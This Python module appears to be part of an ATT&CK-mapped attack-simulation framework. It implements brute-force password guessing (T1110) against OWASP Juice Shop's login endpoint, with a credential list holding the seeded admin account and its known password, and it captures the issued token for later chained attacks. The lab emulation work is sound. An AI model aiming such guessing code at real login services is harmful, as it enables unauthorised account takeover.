"""
techniques/t1110_brute_force.py

ATT&CK: T1110 - Brute Force
Tactic: Credential Access

Attempts authentication against Juice Shop's login endpoint
(/rest/user/login) using a list of common credential pairs.
Juice Shop seeds a default admin account (admin@juice-sh.op)
whose password appears in common password lists — this is one
of Juice Shop's own documented training challenges ("Login Admin").

This technique runs BEFORE the SQLi bypass so the dashboard can
compare: does guessing the password work, or does it only fail
because the SQLi bypass succeeds first? Set continue_on_failure:true
in the campaign YAML so the chain keeps going even if brute force fails.
"""

import time
from core.attack_base import AttackTechnique, AttemptResult

# Typical top-of-list credentials — deliberately not exhaustive.
# Juice Shop's admin password ("admin123") appears near the top.
CREDENTIAL_LIST = [
    ("admin@juice-sh.op", "password"),
    ("admin@juice-sh.op", "admin123"),
    ("admin@juice-sh.op", "123456"),
    ("admin@juice-sh.op", "admin"),
    ("admin@juice-sh.op", "letmein"),
    ("admin@juice-sh.op", "qwerty"),
]


class BruteForceLogin(AttackTechnique):
    technique_id = "T1110"
    technique_name = "Brute Force: Password Guessing"
    tactic = "Credential Access"

    def run(self, session, target_url, context):
        start = session.timer()
        endpoint = "/rest/user/login"

        for i, (email, password) in enumerate(CREDENTIAL_LIST, 1):
            resp = session.post(endpoint, json={"email": email, "password": password})
            if resp.status_code == 200:
                token = resp.json().get("authentication", {}).get("token")
                if token:
                    context["auth_token"] = token
                    session.set_auth_token(token)
                    return AttemptResult(
                        success=True,
                        attempts_count=i,
                        time_taken_ms=session.elapsed_ms(start),
                        response_signal=f"HTTP 200, valid token issued on attempt {i} ({email}:{password})",
                        payload_summary="Common credential list — admin password found in top-10 guesses",
                        target_endpoint=endpoint,
                    )

        return AttemptResult(
            success=False,
            attempts_count=len(CREDENTIAL_LIST),
            time_taken_ms=session.elapsed_ms(start),
            response_signal="No credential pair returned a valid token",
            payload_summary="Exhausted short common-password list without success",
            target_endpoint=endpoint,
        )
